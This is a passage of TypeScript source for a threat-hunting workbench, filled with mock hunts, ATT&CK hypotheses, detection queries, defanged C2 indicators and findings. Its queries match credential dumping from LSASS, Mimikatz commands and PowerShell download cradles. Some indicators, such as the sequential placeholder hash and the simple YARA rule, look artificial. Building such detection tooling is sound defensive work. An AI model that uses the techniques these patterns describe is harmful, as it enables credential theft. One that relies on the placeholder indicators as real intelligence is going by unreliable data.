/**
 * Threat Hunting Workbench - Proactive Threat Hunting & Hypothesis-Driven Investigation Platform
 * Port: 3196
 * 
 * Features:
 * - Hunt Command Center for managing active hunts
 * - Hypothesis Builder for structured threat hypotheses
 * - Query Editor for advanced search
 * - TTP Explorer for MITRE ATT&CK techniques
 * - Indicator Workspace for IOC management
 * - Data Source Panel for log sources
 * - Findings Manager for discoveries
 * - Collaboration Space for team notes
 */

const PORT = 3196;

// ===== IN-MEMORY DATA STORES =====

interface Hunt {
  id: string;
  name: string;
  description: string;
  status: 'planning' | 'active' | 'paused' | 'completed' | 'cancelled';
  priority: 'critical' | 'high' | 'medium' | 'low';
  hypothesisId?: string;
  assignedTo: string[];
  createdAt: string;
  updatedAt: string;
  completedAt?: string;
  findings: number;
  indicators: number;
  queriesExecuted: number;
  tags: string[];
}

interface Hypothesis {
  id: string;
  title: string;
  description: string;
  mitreTactic: string;
  mitreTechnique?: string;
  techniqueId?: string;
  status: 'draft' | 'testing' | 'validated' | 'invalidated' | 'inconclusive';
  confidence: number;
  dataSources: string[];
  queries: SavedQuery[];
  createdAt: string;
  updatedAt: string;
  author: string;
}

interface SavedQuery {
  id: string;
  name: string;
  description: string;
  query: string;
  dataSource: string;
  category: string;
  tags: string[];
  isPublic: boolean;
  author: string;
  executions: number;
  lastExecuted?: string;
  createdAt: string;
}

interface Indicator {
  id: string;
  type: 'ip' | 'domain' | 'hash' | 'url' | 'email' | 'pattern' | 'yara';
  value: string;
  description: string;
  source: string;
  sourceHunt?: string;
  confidence: number;
  severity: 'critical' | 'high' | 'medium' | 'low' | 'info';
  status: 'new' | 'investigating' | 'confirmed' | 'false_positive' | 'benign';
  tags: string[];
  firstSeen: string;
  lastSeen: string;
  context: Record<string, unknown>;
}

interface TTP {
  id: string;
  techniqueId: string;
  name: string;
  tactic: string;
  tacticId: string;
  description: string;
  detection: string;
  platforms: string[];
  queries: DetectionQuery[];
  references: string[];
}

interface DetectionQuery {
  id: string;
  name: string;
  query: string;
  dataSource: string;
  language: string;
}

interface DataSource {
  id: string;
  name: string;
  type: 'windows_event' | 'sysmon' | 'edr' | 'network' | 'dns' | 'proxy' | 'cloud' | 'endpoint';
  status: 'connected' | 'disconnected' | 'error' | 'configuring';
  connectionString: string;
  lastSync: string;
  recordCount: number;
  capabilities: string[];
  retentionDays: number;
}

interface Finding {
  id: string;
  huntId: string;
  title: string;
  description: string;
  severity: 'critical' | 'high' | 'medium' | 'low' | 'info';
  category: string;
  status: 'new' | 'investigating' | 'confirmed' | 'false_positive' | 'remediated';
  indicators: string[];
  artifacts: Artifact[];
  evidence: EvidenceItem[];
  assignedTo?: string;
  createdAt: string;
  updatedAt: string;
}

interface Artifact {
  type: string;
  value: string;
  description: string;
}

interface EvidenceItem {
  type: 'screenshot' | 'log' | 'pcap' | 'memory_dump' | 'file' | 'registry';
  path: string;
  description: string;
  hash?: string;
}

interface Bookmark {
  id: string;
  userId: string;
  itemType: 'hunt' | 'hypothesis' | 'query' | 'indicator' | 'finding' | 'ttp';
  itemId: string;
  note: string;
  createdAt: string;
}

interface Note {
  id: string;
  huntId?: string;
  author: string;
  content: string;
  createdAt: string;
  updatedAt: string;
  mentions: string[];
  attachments: string[];
}

interface HuntTemplate {
  id: string;
  name: string;
  description: string;
  category: string;
  hypothesis: string;
  queries: { name: string; query: string; dataSource: string }[];
  dataSources: string[];
  estimatedDuration: string;
  difficulty: 'beginner' | 'intermediate' | 'advanced' | 'expert';
  tags: string[];
}

// Initialize mock data
const hunts: Hunt[] = [
  {
    id: 'hunt-001',
    name: 'Cobalt Beacon Detection Hunt',
    description: 'Hunt for Cobalt Strike beacon activity using network and process anomalies',
    status: 'active',
    priority: 'critical',
    hypothesisId: 'hyp-001',
    assignedTo: ['hunter-1', 'hunter-2'],
    createdAt: '2025-01-15T08:00:00Z',
    updatedAt: '2025-01-15T14:30:00Z',
    findings: 3,
    indicators: 7,
    queriesExecuted: 12,
    tags: ['cobalt-strike', 'beacon', 'c2', 'apt']
  },
  {
    id: 'hunt-002',
    name: 'Credential Theft Investigation',
    description: 'Investigate potential LSASS memory access and credential dumping attempts',
    status: 'active',
    priority: 'high',
    hypothesisId: 'hyp-002',
    assignedTo: ['hunter-1'],
    createdAt: '2025-01-14T10:00:00Z',
    updatedAt: '2025-01-15T09:15:00Z',
    findings: 2,
    indicators: 4,
    queriesExecuted: 8,
    tags: ['credentials', 'mimikatz', 'lsass', 'theft']
  },
  {
    id: 'hunt-003',
    name: 'Lateral Movement Pattern Analysis',
    description: 'Identify lateral movement techniques including SMB, RDP, and WinRM abuse',
    status: 'paused',
    priority: 'high',
    hypothesisId: 'hyp-003',
    assignedTo: ['hunter-2', 'hunter-3'],
    createdAt: '2025-01-13T09:00:00Z',
    updatedAt: '2025-01-14T16:45:00Z',
    findings: 5,
    indicators: 11,
    queriesExecuted: 18,
    tags: ['lateral-movement', 'smb', 'rdp', 'pivoting']
  },
  {
    id: 'hunt-004',
    name: 'Persistence Mechanism Discovery',
    description: 'Hunt for persistence mechanisms including scheduled tasks, services, and registry keys',
    status: 'completed',
    priority: 'medium',
    hypothesisId: 'hyp-004',
    assignedTo: ['hunter-3'],
    createdAt: '2025-01-10T08:00:00Z',
    updatedAt: '2025-01-12T17:00:00Z',
    completedAt: '2025-01-12T17:00:00Z',
    findings: 8,
    indicators: 15,
    queriesExecuted: 24,
    tags: ['persistence', 'registry', 'services', 'scheduled-tasks']
  },
  {
    id: 'hunt-005',
    name: 'Data Exfiltration Detection',
    description: 'Detect potential data exfiltration through DNS tunneling, cloud storage, and unusual network traffic',
    status: 'planning',
    priority: 'critical',
    assignedTo: [],
    createdAt: '2025-01-15T16:00:00Z',
    updatedAt: '2025-01-15T16:00:00Z',
    findings: 0,
    indicators: 0,
    queriesExecuted: 0,
    tags: ['exfiltration', 'dns-tunneling', 'data-loss', 'cloud']
  }
];

const hypotheses: Hypothesis[] = [
  {
    id: 'hyp-001',
    title: 'Adversaries are using Cobalt Strike beacons for C2 communication',
    description: 'Based on recent threat intelligence, we suspect Cobalt Strike beacon activity in the environment. The hypothesis focuses on detecting sleep mask jitter, Malleable C2 profiles, and common beacon intervals.',
    mitreTactic: 'Command and Control',
    mitreTechnique: 'Application Layer Protocol',
    techniqueId: 'T1071.001',
    status: 'testing',
    confidence: 75,
    dataSources: ['sysmon', 'network', 'edr', 'dns'],
    queries: [],
    createdAt: '2025-01-15T07:30:00Z',
    updatedAt: '2025-01-15T14:00:00Z',
    author: 'hunter-1'
  },
  {
    id: 'hyp-002',
    title: 'Attackers are attempting to dump credentials from LSASS memory',
    description: 'Multiple security alerts suggest credential harvesting activity. This hypothesis investigates LSASS access patterns, known dump tool signatures, and suspicious process relationships.',
    mitreTactic: 'Credential Access',
    mitreTechnique: 'OS Credential Dumping',
    techniqueId: 'T1003.001',
    status: 'testing',
    confidence: 85,
    dataSources: ['sysmon', 'edr', 'windows_event'],
    queries: [],
    createdAt: '2025-01-14T09:00:00Z',
    updatedAt: '2025-01-15T09:00:00Z',
    author: 'hunter-1'
  },
  {
    id: 'hyp-003',
    title: 'Lateral movement is occurring via SMB and RDP protocols',
    description: 'Network analysis shows anomalous SMB and RDP connections between workstations. This hypothesis tests for lateral movement using native Windows administration protocols.',
    mitreTactic: 'Lateral Movement',
    mitreTechnique: 'Remote Services',
    techniqueId: 'T1021',
    status: 'validated',
    confidence: 92,
    dataSources: ['network', 'windows_event', 'edr'],
    queries: [],
    createdAt: '2025-01-13T08:00:00Z',
    updatedAt: '2025-01-14T16:00:00Z',
    author: 'hunter-2'
  },
  {
    id: 'hyp-004',
    title: 'Persistence is established through registry run keys and scheduled tasks',
    description: 'Investigate common persistence mechanisms that survive reboots. Focus on Run/RunOnce keys, scheduled tasks with suspicious commands, and service installations.',
    mitreTactic: 'Persistence',
    mitreTechnique: 'Boot or Logon Initialization Scripts',
    techniqueId: 'T1547.001',
    status: 'validated',
    confidence: 88,
    dataSources: ['windows_event', 'sysmon', 'edr'],
    queries: [],
    createdAt: '2025-01-10T07:00:00Z',
    updatedAt: '2025-01-12T16:00:00Z',
    author: 'hunter-3'
  },
  {
    id: 'hyp-005',
    title: 'Living-off-the-Land (LotL) binaries are being abused for execution',
    description: 'Suspect that attackers are using legitimate system tools (powershell.exe, certutil.exe, bitsadmin.exe) for malicious purposes.',
    mitreTactic: 'Defense Evasion',
    mitreTechnique: 'System Binary Proxy Execution',
    techniqueId: 'T1218',
    status: 'draft',
    confidence: 60,
    dataSources: ['sysmon', 'edr', 'windows_event'],
    queries: [],
    createdAt: '2025-01-15T15:00:00Z',
    updatedAt: '2025-01-15T15:00:00Z',
    author: 'hunter-2'
  }
];

const savedQueries: SavedQuery[] = [
  {
    id: 'query-001',
    name: 'Cobalt Strike Beacon Detection',
    description: 'Detects potential Cobalt Strike beacon activity based on sleep intervals and HTTP patterns',
    query: "EventID=4656 OR EventID=4688 WHERE ProcessName CONTAINS 'powershell' AND CommandLine MATCHES '.*-enc.*|.*-encodedcommand.*' AND ParentProcessName NOT IN ('explorer.exe', 'svchost.exe')",
    dataSource: 'Windows Event Logs',
    category: 'C2 Detection',
    tags: ['cobalt-strike', 'beacon', 'c2', 'detection'],
    isPublic: true,
    author: 'hunter-1',
    executions: 47,
    lastExecuted: '2025-01-15T14:25:00Z',
    createdAt: '2025-01-10T10:00:00Z'
  },
  {
    id: 'query-002',
    name: 'Mimikatz LSASS Access Detection',
    description: 'Detects processes accessing LSASS memory, a common credential dumping technique',
    query: "EventID=10 WHERE TargetImage LIKE '%lsass.exe%' AND GrantedAccess CONTAINS '0x1010' AND NOT Image IN ('wininit.exe', 'csrss.exe', 'services.exe', 'lsass.exe', 'smss.exe', 'taskhostw.exe')",
    dataSource: 'Sysmon',
    category: 'Credential Access',
    tags: ['mimikatz', 'lsass', 'credentials', 'dump'],
    isPublic: true,
    author: 'hunter-1',
    executions: 123,
    lastExecuted: '2025-01-15T09:10:00Z',
    createdAt: '2025-01-05T11:00:00Z'
  },
  {
    id: 'query-003',
    name: 'Suspicious SMB Lateral Movement',
    description: 'Identifies unusual SMB connections that may indicate lateral movement',
    query: "EventID=5145 WHERE ShareName LIKE '\\\\*\\IPC$' OR ShareName LIKE '\\\\*\\ADMIN$' AND RelativeTargetName IN ('svcctl', 'winreg') AND SubjectUserName NOT LIKE '%$'",
    dataSource: 'Windows Event Logs',
    category: 'Lateral Movement',
    tags: ['smb', 'lateral-movement', 'ipc', 'psexec'],
    isPublic: true,
    author: 'hunter-2',
    executions: 89,
    lastExecuted: '2025-01-14T16:20:00Z',
    createdAt: '2025-01-08T09:00:00Z'
  },
  {
    id: 'query-004',
    name: 'DNS Tunneling Detection',
    description: 'Detects potential DNS exfiltration based on query length and entropy',
    query: "DNS WHERE QueryLength > 50 AND Entropy > 4.5 AND ResponseCode = 'NOERROR' AND NOT Domain IN ('_tcp._domain', '_udp._domain') GROUP BY SourceIP HAVING COUNT(DISTINCT Subdomain) > 20",
    dataSource: 'Network/DNS',
    category: 'Exfiltration',
    tags: ['dns', 'tunneling', 'exfiltration', 'covert'],
    isPublic: true,
    author: 'hunter-3',
    executions: 34,
    lastExecuted: '2025-01-13T11:45:00Z',
    createdAt: '2025-01-06T14:00:00Z'
  },
  {
    id: 'query-005',
    name: 'PowerShell Script Block Logging',
    description: 'Captures and analyzes PowerShell script execution for malicious content',
    query: "EventID=4104 WHERE ScriptBlockText MATCHES '(?i)(Invoke-Expression|IEX|DownloadString|DownloadFile|Net.WebClient) .* (http|https)' OR ScriptBlockText CONTAINS 'Base64String' AND Length > 500",
    dataSource: 'Windows Event Logs',
    category: 'Execution',
    tags: ['powershell', 'script-block', 'execution', 'malicious'],
    isPublic: true,
    author: 'hunter-1',
    executions: 256,
    lastExecuted: '2025-01-15T14:55:00Z',
    createdAt: '2024-12-20T08:00:00Z'
  },
  {
    id: 'query-006',
    name: 'Registry Persistence Detection',
    description: 'Detects modifications to common registry persistence locations',
    query: "EventID=4657 WHERE ObjectName LIKE '%\\Software\\Microsoft\\Windows\\CurrentVersion\\Run%' OR ObjectName LIKE '%\\Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce%' OR ObjectName LIKE '%\\SYSTEM\\CurrentControlSet\\Services%'",
    dataSource: 'Windows Event Logs',
    category: 'Persistence',
    tags: ['registry', 'persistence', 'run-keys', 'services'],
    isPublic: true,
    author: 'hunter-3',
    executions: 67,
    lastExecuted: '2025-01-12T15:30:00Z',
    createdAt: '2025-01-02T10:00:00Z'
  },
  {
    id: 'query-007',
    name: 'Unusual Process Creation Patterns',
    description: 'Detects abnormal parent-child process relationships indicating potential compromise',
    query: "EventID=1 WHERE (ParentImage LIKE '%\\word.exe%' AND Image LIKE '%\\cmd.exe%') OR (ParentImage LIKE '%\\excel.exe%' AND Image LIKE '%\\powershell.exe%') OR (ParentImage LIKE '%\\outlook.exe%' AND Image NOT IN ('outlook.exe'))",
    dataSource: 'Sysmon',
    category: 'Anomaly Detection',
    tags: ['process', 'anomaly', 'parent-child', 'office-macro'],
    isPublic: true,
    author: 'hunter-2',
    executions: 178,
    lastExecuted: '2025-01-15T13:40:00Z',
    createdAt: '2024-12-15T09:00:00Z'
  },
  {
    id: 'query-008',
    name: 'Scheduled Task Creation Analysis',
    description: 'Monitors creation of scheduled tasks which may indicate persistence',
    query: "EventID=4698 WHERE TaskName NOT LIKE '%\\Microsoft\\%' AND (TaskContent CONTAINS 'powershell' OR TaskContent CONTAINS 'cmd /c' OR TaskContent CONTAINS 'bitsadmin' OR TaskContent CONTAINS 'certutil') AND AuthorizingContext NOT LIKE '%SYSTEM%'",
    dataSource: 'Windows Event Logs',
    category: 'Persistence',
    tags: ['scheduled-task', 'persistence', 'creation', 'detection'],
    isPublic: false,
    author: 'hunter-1',
    executions: 23,
    lastExecuted: '2025-01-11T10:20:00Z',
    createdAt: '2025-01-04T12:00:00Z'
  }
];

const indicators: Indicator[] = [
  {
    id: 'ioc-001',
    type: 'ip',
    value: '185.141.63[.]81',
    description: 'Known Cobalt Strike team server IP associated with APT29',
    source: 'Threat Intelligence Feed',
    sourceHunt: 'hunt-001',
    confidence: 95,
    severity: 'critical',
    status: 'confirmed',
    tags: ['cobalt-strike', 'apt29', 'c2', 'team-server'],
    firstSeen: '2025-01-10T00:00:00Z',
    lastSeen: '2025-01-15T08:30:00Z',
    context: { country: 'RU', asn: 'AS9009', reputation: 'malicious' }
  },
  {
    id: 'ioc-002',
    type: 'hash',
    value: 'a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6e7f8a9b0c1d2e3f4a5b6c7d8e9f0a1b2',
    description: 'SHA256 of Mimikatz variant used in credential theft campaign',
    source: 'Malware Analysis',
    sourceHunt: 'hunt-002',
    confidence: 98,
    severity: 'critical',
    status: 'confirmed',
    tags: ['mimikatz', 'credential-theft', 'lsass', 'malware'],
    firstSeen: '2025-01-12T00:00:00Z',
    lastSeen: '2025-01-14T14:22:00Z',
    context: { family: 'Mimikatz', type: 'executable', compilation: '2025-01-10' }
  },
  {
    id: 'ioc-003',
    type: 'domain',
    value: 'update-cdn365[.]com',
    description: 'Domain used for C2 communication mimicking legitimate CDN',
    source: 'DNS Logs',
    sourceHunt: 'hunt-001',
    confidence: 88,
    severity: 'high',
    status: 'investigating',
    tags: ['c2', 'dnstunnel', 'cdn-spoof', 'beacon'],
    firstSeen: '2025-01-13T06:00:00Z',
    lastSeen: '2025-01-15T12:00:00Z',
    context: { registrar: 'NameCheap', created: '2025-01-08', ns: ['ns1.dnshelp.net'] }
  },
  {
    id: 'ioc-004',
    type: 'url',
    value: 'http://185.141.63[.]81:443/api/update',
    description: 'Cobalt Strike beacon URL with update伪装',
    source: 'Network Traffic',
    sourceHunt: 'hunt-001',
    confidence: 92,
    severity: 'critical',
    status: 'confirmed',
    tags: ['cobalt-strike', 'beacon', 'c2-url', 'https'],
    firstSeen: '2025-01-14T03:00:00Z',
    lastSeen: '2025-01-15T14:00:00Z',
    context: { method: 'POST', user_agent: 'Mozilla/5.0 (compatible)', interval: '60s' }
  },
  {
    id: 'ioc-005',
    type: 'pattern',
    value: '*\\AppData\\Local\\Temp\\*\\*.dat',
    description: 'Common Cobalt Strike payload staging location pattern',
    source: 'Hunt Analysis',
    sourceHunt: 'hunt-001',
    confidence: 75,
    severity: 'high',
    status: 'investigating',
    tags: ['cobalt-strike', 'staging', 'temp-dir', 'dropper'],
    firstSeen: '2025-01-14T00:00:00Z',
    lastSeen: '2025-01-15T10:00:00Z',
    context: { file_types: ['dll', 'dat', 'bin'], avg_size: '512KB' }
  },
  {
    id: 'ioc-006',
    type: 'ip',
    value: '45.33.32[.]156',
    description: 'IP associated with lateral movement RDP brute force',
    source: 'Firewall Logs',
    sourceHunt: 'hunt-003',
    confidence: 82,
    severity: 'high',
    status: 'confirmed',
    tags: ['rdp', 'brute-force', 'lateral-movement', 'external'],
    firstSeen: '2025-01-11T00:00:00Z',
    lastSeen: '2025-01-14T18:00:00Z',
    context: { country: 'US', port: 3389, attempt_count: 1247 }
  },
  {
    id: 'ioc-007',
    type: 'yara',
    value: 'rule CobaltStrike_Auto : Trojan {\n  meta:\n    description = "Detects Cobalt Strike beacon"\n    author = "Threat Hunting Team"\n    date = "2025-01-15"\n  strings:\n    $s1 = "This program cannot be run in DOS mode" nocase\n    $s2 = "pk certificate" ascii wide\n    $s3 = "/?id=" ascii wide\n  condition:\n    all of them}',
    description: 'YARA rule for detecting Cobalt Strike beacon artifacts',
    source: 'Custom Rule',
    sourceHunt: 'hunt-001',
    confidence: 90,
    severity: 'high',
    status: 'new',
    tags: ['yara', 'cobalt-strike', 'beacon-detection', 'signature'],
    firstSeen: '2025-01-15T14:00:00Z',
    lastSeen: '2025-01-15T14:00:00Z',
    context: { coverage: 'CS 4.x', false_positive_rate: 'low' }
  }
];

const ttps: TTP[] = [
  {
    id: 'ttp-001',
    techniqueId: 'T1059.001',
    name: 'PowerShell',
    tactic: 'Execution',
    tacticId: 'TA0002',
    description: 'PowerShell may be used by adversaries to execute code. PowerShell can invoke executables and perform various administrative tasks.',
    detection: 'Monitor for PowerShell execution, especially with encoded commands, download cradles, or suspicious flags like -Enc, -NoP, -W Hidden.',
    platforms: ['Windows', 'macOS', 'Linux'],
    queries: [
      { id: 'dq-001', name: 'Encoded PowerShell Commands', query: "ProcessCreation WHERE ProcessName='powershell.exe' AND CommandLine Contains '-enc'", dataSource: 'Sysmon', language: 'KQL' },
      { id: 'dq-002', name: 'PowerShell Download Cradle', query: "ProcessCreation WHERE ProcessName='powershell.exe' AND CommandLine Matches '.*Net.WebClient.*DownloadString'", dataSource: 'EDR', language: 'KQL' }
    ],
    references: ['https://attack.mitre.org/techniques/T1059/001/']
  },
  {
    id: 'ttp-002',
    techniqueId: 'T1003.001',
    name: 'LSASS Memory',
    tactic: 'Credential Access',
    tacticId: 'TA0006',
    description: 'Adversaries may attempt to access credential material stored in the Local Security Authority Subsystem Service (LSASS) process memory.',
    detection: 'Monitor for process handle access to lsass.exe with specific access rights (0x1010). Alert on known dump tools.',
    platforms: ['Windows'],
    queries: [
      { id: 'dq-003', name: 'LSASS Access Detection', query: "ProcessAccess WHERE TargetProcess='lsass.exe' AND GrantedAccess Contains '0x1010'", dataSource: 'Sysmon', language: 'KQL' },
      { id: 'dq-004', name: 'Mimikatz Command Line', query: "ProcessCreation WHERE CommandLine Contains 'sekurlsa' OR CommandLine Contains 'privilege::debug'", dataSource: 'EDR', language: 'KQL' }
    ],
    references: ['https://attack.mitre.org/techniques/T1003/001/']
  },
  {
    id: 'ttp-003',
    techniqueId: 'T1021.002',
    name: 'SMB/Windows Admin Shares',
    tactic: 'Lateral Movement',
    tacticId: 'TA0008',
    description: 'Adversaries may use SMB to connect to remote systems for lateral movement. Windows admin shares (C$, ADMIN$, IPC$) are commonly abused.',
    detection: 'Monitor for unusual SMB connections to admin shares, especially from non-admin systems or at unusual times.',
    platforms: ['Windows'],
    queries: [
      { id: 'dq-005', name: 'Admin Share Access', query: "FileShareAccess WHERE ShareName In ('ADMIN$', 'IPC$', 'C$') AND AccessMask Contains 'Write'", dataSource: 'Windows Events', language: 'KQL' },
      { id: 'dq-006', name: 'SMB Session Creation', query: "NetworkConnection WHERE Port=445 AND Direction='Outbound' AND Not DestinationSubnet In ('10.0.0.0/8', '192.168.0.0/16')", dataSource: 'EDR', language: 'KQL' }
    ],
    references: ['https://attack.mitre.org/techniques/T1021/002/']
  },
  {
    id: 'ttp-004',
    techniqueId: 'T1071.001',
    name: 'Web Protocols - HTTP',
    tactic: 'Command and Control',
    tacticId: 'TA0011',
    description: 'Adversaries may use HTTP or HTTPS for C2 communications. Web traffic is often allowed through firewalls making it ideal for C2.',
    detection: 'Monitor for HTTP connections to unusual destinations, long-lived connections, beacon-like behavior, or high data transfer periods.',
    platforms: ['Windows', 'macOS', 'Linux'],
    queries: [
      { id: 'dq-007', name: 'HTTP Beacon Detection', query: "NetworkConnection WHERE Port In (80, 443) AND Duration>300 AND IntervalVariance<10%", dataSource: 'Network', language: 'KQL' },
      { id: 'dq-008', name: 'Unusual User-Agent', query: "HTTPRequest WHERE UserAgent Not In CommonAgents AND DestinationNotInWhitelist", dataSource: 'Proxy', language: 'KQL' }
    ],
    references: ['https://attack.mitre.org/techniques/T1071/001/']
  },
  {
    id: 'ttp-005',
    techniqueId: 'T1547.001',
    name: 'Registry Run Keys / Startup Folder',
    tactic: 'Persistence',
    tacticId: 'TA0003',
    description: 'Adversaries may use registry run keys or startup folder for persistence. These mechanisms execute programs during user logon.',
    detection: 'Monitor registry modifications to Run/RunOnce keys and Startup folder changes. Alert on new entries from non-admin users.',
    platforms: ['Windows'],
    queries: [
      { id: 'dq-009', name: 'Run Key Modification', query: "RegistryEvent WHERE KeyPath Contains 'CurrentVersion\\Run' AND Not Value In KnownGoodValues", dataSource: 'Sysmon', language: 'KQL' },
      { id: 'dq-010', name: 'Startup Folder Change', query: "FileCreation WHERE TargetFilename Contains 'Startup' AND Not Creator In ('SystemAdmin')", dataSource: 'EDR', language: 'KQL' }
    ],
    references: ['https://attack.mitre.org/techniques/T1547/001/']
  },
  {
    id: 'ttp-006',
    techniqueId: 'T1048.003',
    name: 'Exfiltration Over Alternative Protocol - DNS',
    tactic: 'Exfiltration',
    tacticId: 'TA0010',
    description: 'Adversaries may use DNS for data exfiltration. Data is encoded in DNS queries and sent to attacker-controlled domains.',
    detection: 'Monitor for unusually long DNS queries, high entropy subdomains, DNS tunneling tools, and excessive query volumes to single domains.',
    platforms: ['Windows', 'macOS', 'Linux'],
    queries: [
      { id: 'dq-011', name: 'Long DNS Queries', query: "DnsQuery WHERE QueryLength>50 AND Entropy>4.5", dataSource: 'DNS Server', language: 'KQL' },
      { id: 'dq-012', name: 'DNS Tunnel Volume', query: "DnsQuery GROUP BY Domain HAVING Count>100 AND UniqueSubdomains>50", dataSource: 'DNS Server', language: 'KQL' }
    ],
    references: ['https://attack.mitre.org/techniques/T1048/003/']
  },
  {
    id: 'ttp-007',
    techniqueId: 'T1218.010',
    name: 'Regsvr32',
    tactic: 'Defense Evasion',
    tacticId: 'TA0005',
    description: 'Adversaries may use Regsvr32 to proxy execution of code. Regsvr32.exe can load and execute DLLs via scrobj.dll.',
    detection: 'Monitor for regsvr32.exe execution with scripts (.sct) or unusual DLL paths. Alert on regsvr32 loading from temp directories.',
    platforms: ['Windows'],
    queries: [
      { id: 'dq-013', name: 'Regsvr32 Script Execution', query: "ProcessCreation WHERE Image='regsvr32.exe' AND CommandLine Contains '.sct'", dataSource: 'Sysmon', language: 'KQL' },
      { id: 'dq-014', name: 'Regsvr32 Network Connection', query: "NetworkConnection WHERE InitiatingProcess='regsvr32.exe'", dataSource: 'EDR', language: 'KQL' }
    ],
    references: ['https://attack.mitre.org/techniques/T1218/010/']
  },
  {
    id: 'ttp-008',
    techniqueId: 'T1562.001',
    name: 'Impair Defenses: Disable or Modify Tools',
    tactic: 'Defense Evasion',
    tacticId: 'TA0005',
    description: 'Adversaries may disable security tools to avoid detection. This includes disabling antivirus, firewall, or EDR solutions.',
    detection: 'Monitor for processes attempting to stop security services, modify security configurations, or delete security-related files.',
    platforms: ['Windows', 'macOS', 'Linux'],
    queries: [
      { id: 'dq-015', name: 'AV Service Stop', query: "ServiceChange WHERE ServiceName In ('WinDefend', 'MsMpEng', 'cbservice', 'SentinelAgent') AND NewState='Stopped'", dataSource: 'Windows Events', language: 'KQL' },
      { id: 'dq-016', name: 'Security Tool Termination', query: "ProcessTermination WHERE TargetProcess In ('msmpeng.exe', 'cb.exe', 'sentinelagent.exe')", dataSource: 'EDR', language: 'KQL' }
    ],
    references: ['https://attack.mitre.org/techniques/T1562/001/']
  }
];

const dataSources: DataSource[] = [
  {
    id: 'ds-001',
    name: 'Windows Security Event Log',
    type: 'windows_event',
    status: 'connected',
    connectionString: 'wevt://dc01.corp.local/Security',
    lastSync: '2025-01-15T14:58:00Z',
    recordCount: 15284739,
    capabilities: ['authentication', 'process_creation', 'registry_audit', 'object_access', 'policy_change'],
    retentionDays: 90
  },
  {
    id: 'ds-002',
    name: 'Sysmon (System Monitor)',
    type: 'sysmon',
    status: 'connected',
    connectionString: 'sysmon://collector.corp.local:514',
    lastSync: '2025-01-15T14:59:00Z',
    recordCount: 8934211,
    capabilities: ['process_creation', 'network_connection', 'registry_change', 'file_create', 'dns_query', 'image_load', 'process_access'],
    retentionDays: 60
  },
  {
    id: 'ds-003',
    name: 'CrowdStrike Falcon EDR',
    type: 'edr',
    status: 'connected',
    connectionString: 'falcon://api.crowdstrike.com',
    lastSync: '2025-01-15T14:57:00Z',
    recordCount: 24561893,
    capabilities: ['process_detection', 'disk_io', 'network_detection', 'user_activity', 'script_execution', 'custom_ioa'],
    retentionDays: 365
  },
  {
    id: 'ds-004',
    name: 'Zeek/Bro Network Logs',
    type: 'network',
    status: 'connected',
    connectionString: 'zeek://sensor-01.corp.local:5514',
    lastSync: '2025-01-15T14:56:00Z',
    recordCount: 67452891,
    capabilities: ['conn', 'dns', 'http', 'ssl', 'files', 'sip', 'dhcp', 'ntp'],
    retentionDays: 30
  },
  {
    id: 'ds-005',
    name: 'CoreDNS Resolver',
    type: 'dns',
    status: 'connected',
    connectionString: 'dns://dns01.corp.local:53',
    lastSync: '2025-01-15T14:59:00Z',
    recordCount: 34219876,
    capabilities: ['query_log', 'response_log', 'zone_transfer', 'cache_inspection'],
    retentionDays: 14
  },
  {
    id: 'ds-006',
    name: 'Squid Proxy Logs',
    type: 'proxy',
    status: 'error',
    connectionString: 'squid://proxy.corp.local:3128',
    lastSync: '2025-01-15T12:30:00Z',
    recordCount: 12845623,
    capabilities: ['http_access', 'ssl_bump', 'url_category', 'bandwidth'],
    retentionDays: 45
  },
  {
    id: 'ds-007',
    name: 'Azure AD Sign-in Logs',
    type: 'cloud',
    status: 'connected',
    connectionString: 'azure://graph.microsoft.com/v1.0/auditLogs',
    lastSync: '2025-01-15T14:55:00Z',
    recordCount: 4567891,
    capabilities: ['sign_in', 'audit', 'provisioning', 'risk_detection', 'mfa_events'],
    retentionDays: 180
  },
  {
    id: 'ds-008',
    name: 'Carbon Black Response',
    type: 'edr',
    status: 'configuring',
    connectionString: 'carbonblack://defense.confer.io',
    lastSync: null,
    recordCount: 0,
    capabilities: ['process', 'filemod', 'netconn', 'regmod', 'crossproc'],
    retentionDays: 180
  }
];

const findings: Finding[] = [
  {
    id: 'find-001',
    huntId: 'hunt-001',
    title: 'Cobalt Strike Beacon Detected on WS-0142',
    description: 'Strong indicators of Cobalt Strike beacon activity detected on workstation WS-0142. Beacon interval approximately 60 seconds with high jitter pattern consistent with Malleable C2 profile.',
    severity: 'critical',
    category: 'Malware',
    status: 'investigating',
    indicators: ['ioc-001', 'ioc-004', 'ioc-005'],
    artifacts: [
      { type: 'process', value: 'update.exe', description: 'Beacon process masquerading as software updater' },
      { type: 'file', value: 'C:\\Users\\admin\\AppData\\Local\\Temp\\update.dat', description: 'Payload staging file' },
      { type: 'registry', value: 'HKCU\\Software\\Microsoft\\CurrentVersion\\Run\\UpdateService', description: 'Persistence mechanism' }
    ],
    evidence: [
      { type: 'log', path: '/evidence/hunt-001/sysmon_ws-0142.json', description: 'Sysmon process creation events' },
      { type: 'pcap', path: '/evidence/hunt-001/network_capture.pcap', description: 'Network traffic showing beacon pattern' }
    ],
    assignedTo: 'hunter-1',
    createdAt: '2025-01-15T08:15:00Z',
    updatedAt: '2025-01-15T14:30:00Z'
  },
  {
    id: 'find-002',
    huntId: 'hunt-001',
    title: 'Suspicious PowerShell Encoded Command',
    description: 'Detected encoded PowerShell command executed from Word document macro. Command downloads additional payload from known C2 infrastructure.',
    severity: 'high',
    category: 'Initial Access',
    status: 'confirmed',
    indicators: ['ioc-004'],
    artifacts: [
      { type: 'process', value: 'powershell.exe -enc XYZ...', description: 'Base64 encoded command' },
      { type: 'file', value: 'C:\\Users\\victim\\Downloads\\invoice.docx', description: 'Malicious document' }
    ],
    evidence: [
      { type: 'log', path: '/evidence/hunt-001/powershell_block.log', description: 'Script block logging capture' }
    ],
    assignedTo: 'hunter-2',
    createdAt: '2025-01-15T10:45:00Z',
    updatedAt: '2025-01-15T12:00:00Z'
  },
  {
    id: 'find-003',
    huntId: 'hunt-002',
    title: 'LSASS Memory Access by Unknown Process',
    description: 'Process "svchost.exe" (PID 4892) with incorrect parent attempted to open LSASS with PROCESS_VM_READ access. Process image hash does not match legitimate svchost.exe.',
    severity: 'critical',
    category: 'Credential Access',
    status: 'investigating',
    indicators: ['ioc-002'],
    artifacts: [
      { type: 'process', value: 'svchost.exe (fake)', description: 'Impersonated legitimate process' },
      { type: 'hash', value: 'a1b2c3d4e5f6... (SHA256)', description: 'Mismatched file hash' }
